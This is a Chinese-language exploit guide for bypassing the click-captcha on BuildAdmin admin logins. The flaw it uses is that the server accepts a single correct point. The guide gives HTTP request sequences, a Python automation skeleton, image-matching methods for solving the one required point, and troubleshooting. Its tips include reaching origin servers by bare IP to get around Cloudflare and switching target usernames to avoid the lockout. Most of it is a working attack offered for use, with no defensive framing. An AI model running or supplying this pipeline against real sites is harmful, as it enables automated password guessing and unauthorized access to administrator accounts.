# BuildAdmin ClickCaptcha 点选验证码：单点绕过 + 自动化求解

## 1. 原理（源码级）

`extend/ba/ClickCaptcha.php`：

- `creat()`：生成题目后把 `text`（目标文案数组，如 `["<香蕉>","县"]`）明文放在 `data` 里随图返回，`base64` 是整张 350x200 PNG。
- `check()`：遍历**客户端提交的坐标点**逐个比对目标：

```php
foreach ($xyArr as $k => $v) {
    // 用 $k 去取 textArr['text'][$k] 的包围盒做命中判断
    // 命中即 return true
}
```

没有 `count($xyArr) == count($textArr['text'])` 的完整性校验 —— 题目要 2 点，只提交 1 点就只验 `text[0]`，命中一个目标即通过。

素材全部固定在 `public/static/`（背景图、字体、图标），且题目文案明文下发，所以「解算」退化成「在已知素材库里定位 1 个目标」，可 100% 程序化。

## 2. 前置条件

- 目标 BuildAdmin 管理端开启 `admin_login_captcha`：
  `GET /index.php/admin/index/login` → `{"code":1,"msg":"","data":{"captcha":true}}`
- 能直连真实源站（CF 前置域返回 530/1016 时按裸 IP 直连；本机有代理要 `--noproxy '*'`）。
- 无需账号、Cookie、会话；接口无 IP 限速（`X-Rate-Limit-*` 全 0）。
- 仅受 `admin_login_retry`（默认 10）失败计数锁定约束。

## 3. 请求序列

```http
### 0) 指纹
GET /index.php/admin/index/login HTTP/1.1
Host: <BA_HOST>
User-Agent: Mozilla/5.0

HTTP/1.1 200 (61B)
{"code":1,"msg":"","data":{"captcha":true}}
```

```http
### 1) 未鉴权取题（id 任意 uuid）
GET /index.php/api/common/clickCaptcha?id=486df8e5-c464-4c9a-ae69-22ffb121ca1a HTTP/1.1
Host: <BA_HOST>

HTTP/1.1 200
{"code":1,"msg":"","data":{
  "id":"486df8e5-...",
  "text":["<香蕉>","县"],
  "base64":"data:image/png;base64,...",
  "width":350,"height":200
}}
```

```http
### 2) 只提交 1 个点（题目要求 2 个）→ 通过验证码，进入口令校验
POST /index.php/admin/index/login HTTP/1.1
Host: <BA_HOST>
Content-Type: application/x-www-form-urlencoded

username=nosuchadmin_9071&password=Abc123456&captchaId=486df8e5-...&captchaInfo=125,146;350;200

HTTP/1.1 200
{"code":0,"msg":"用户名不正确","data":null}
```

```http
### 3) 对照：不解算/乱填 → 被拦
POST /index.php/admin/index/login HTTP/1.1
Host: <BA_HOST>
Content-Type: application/x-www-form-urlencoded

username=nosuchadmin_9071&password=Abc123456&captchaId=<uuid>&captchaInfo=1,1;350;200

HTTP/1.1 200
{"code":0,"msg":"验证码错误！","data":null}
```

```http
### 4) 复用同一 captchaId → 一次性，已删除
POST /index.php/admin/index/login（同 id + 同 captchaInfo）

HTTP/1.1 200
{"code":0,"msg":"验证码错误！","data":null}
```

`captchaInfo` 格式：`<x>,<y>;<width>;<height>`（实测 `251,103;350;200`）。

## 4. 最小自动化骨架（Python，仅 HTTP 部分；解算按 §5）

```python
import json, uuid, urllib.request, urllib.parse

BASE = "http://<BA_HOST>"

def get_captcha():
    cid = str(uuid.uuid4())
    url = f"{BASE}/index.php/api/common/clickCaptcha?id={cid}"
    with urllib.request.urlopen(url, timeout=10) as r:
        d = json.loads(r.read())["data"]
    return d["id"], d["text"], d["base64"], d["width"], d["height"]

def login(user, pwd, cid, info):
    body = urllib.parse.urlencode({
        "username": user, "password": pwd,
        "captchaId": cid, "captchaInfo": info,
    }).encode()
    req = urllib.request.Request(
        f"{BASE}/index.php/admin/index/login", data=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST")
    with urllib.request.urlopen(req, timeout=10) as r:
        return json.loads(r.read())

if __name__ == "__main__":
    cid, text, img, w, h = get_captcha()
    x, y = solve_first_point(img, text[0], w, h)   # 只需 text[0]
    print(login("nosuchadmin_probe", "Abc123456", cid, f"{x},{y};{w};{h}"))
    # 期望 {"code":0,"msg":"用户名不正确"} —— 验证码已被绕过
```

## 5. 解算（只需 1 点）

```text
素材准备：一次性把站点 public/static/ 下的背景图、字体文件、图标整套拉下来建模板库。
图标项（text[0] 形如 "<香蕉>" / "<自行车>" / "<狼头>"）：
  在题目图上按背景差分取出前景块 → 与图标模板等比缩放后逐位置做像素差
  → 取最小复合误差，实测 0.26 量级即可判定命中。
汉字项（text[0] 形如 "县"/"盖"/"以"/"梁"）：
  用站点自带字体把该字渲染到目标字号 → 与前景块做 FFT-SSD 相关
  → 实测最优值 0.155 级与次优有足够区分度。
人工兜底：题目只有 1 个目标要定位，看图点一下即可，成本远低于完整 N 点。
```

## 6. 判据与失败排查

| 响应 | 含义 |
|---|---|
| `{"code":0,"msg":"用户名不正确"}` | 验证码已通过，进入口令比对（缺陷生效） |
| `{"code":0,"msg":"密码不正确"}` | 同上，账号存在且口令错 |
| `{"code":0,"msg":"验证码错误！"}` | 验证码未通过（对照组的基线） |
| 带 token 的 `data` | 登录成功 |

常见失败原因：
1. `captchaId` 复用 —— 一次性，每个口令都要重新取题。
2. `captchaInfo` 格式错（必须是 `x,y;w;h`，坐标为点击点像素）。
3. 本机 HTTP 代理接管：出现代理页/奇怪 200 → 加 `--noproxy '*'`。
4. 打到了 Cloudflare 面：530 / error code 1016 → 按裸 IP 直连源站。
5. 目标已修复：源码改成校验提交点数等于目标数后，单点必然返回「验证码错误！」，此时必须提交全部 N 点。
6. 触到 `admin_login_retry`（默认 10）锁定 → 停手等释放或换目标账号名，别硬灌。